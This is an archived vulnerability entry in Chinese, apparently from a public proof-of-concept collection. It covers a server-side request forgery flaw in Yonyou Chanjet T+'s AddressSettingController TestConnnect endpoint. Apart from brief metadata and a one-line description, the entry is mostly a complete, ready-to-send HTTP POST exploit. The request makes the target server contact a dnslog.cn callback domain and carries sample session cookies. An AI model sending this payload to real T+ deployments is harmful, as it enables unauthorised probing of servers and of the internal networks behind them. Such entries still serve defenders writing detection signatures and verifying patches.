---
title: 用友畅捷通T+ AddressSettingController 服务端请求伪造漏洞
cve: ''
severity: 中危
type: Other
vendor: 用友
product: 畅捷通T+
published: '2024-08-02'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=754930
biupoc_url: https://poc.biu.life/ti/MH8RYgU-WA0eFUuS1X1lH0d0w2DEjcLzVxd0VF4-ctLriL0IqQ-7AvpKheUtkyWoF6w-mL6FF5wzhUXelZDeSjuJU9ZGXxwP4BK-Uq_Ao8a9oxZTiclcX98XSupF_qsRMg
references: []
---

# 用友畅捷通T+ AddressSettingController 服务端请求伪造漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MH8RYgU-WA0eFUuS1X1lH0d0w2DEjcLzVxd0VF4-ctLriL0IqQ-7AvpKheUtkyWoF6w-mL6FF5wzhUXelZDeSjuJU9ZGXxwP4BK-Uq_Ao8a9oxZTiclcX98XSupF_qsRMg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：Other
- **影响产品**：畅捷通T+
- **收录日期**：2024-08-02
- **PoC 状态**：Public

## 描述

用友畅捷通T+存在服务端请求伪造漏洞，该漏洞是由于AddressSettingController接口对用户发送的请求验证不当导致的。

## PoC

```http
POST /tplus/ajaxpro/Ufida.T.SM.UIP.UA.AddressSettingController,Ufida.T.SM.UIP.ashx?method=TestConnnect HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Connection: close
Cookie: ASP.NET_SessionId=sfzg0pgxvld3ltgimecqkjg4; Hm_lvt_fd4ca40261bc424e2d120b806d985a14=1721822405; Hm_lpvt_fd4ca40261bc424e2d120b806d985a14=1721822415; HMACCOUNT=AFE08148BD092161
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 36

{
  "address":"bftsce.dnslog.cn"
}
```

独立文件：[`pocs/2024/2024_用友畅捷通t-addresssettingcontroller-服务端请求伪造漏洞.http`](../../pocs/2024/2024_用友畅捷通t-addresssettingcontroller-服务端请求伪造漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=754930
- 无
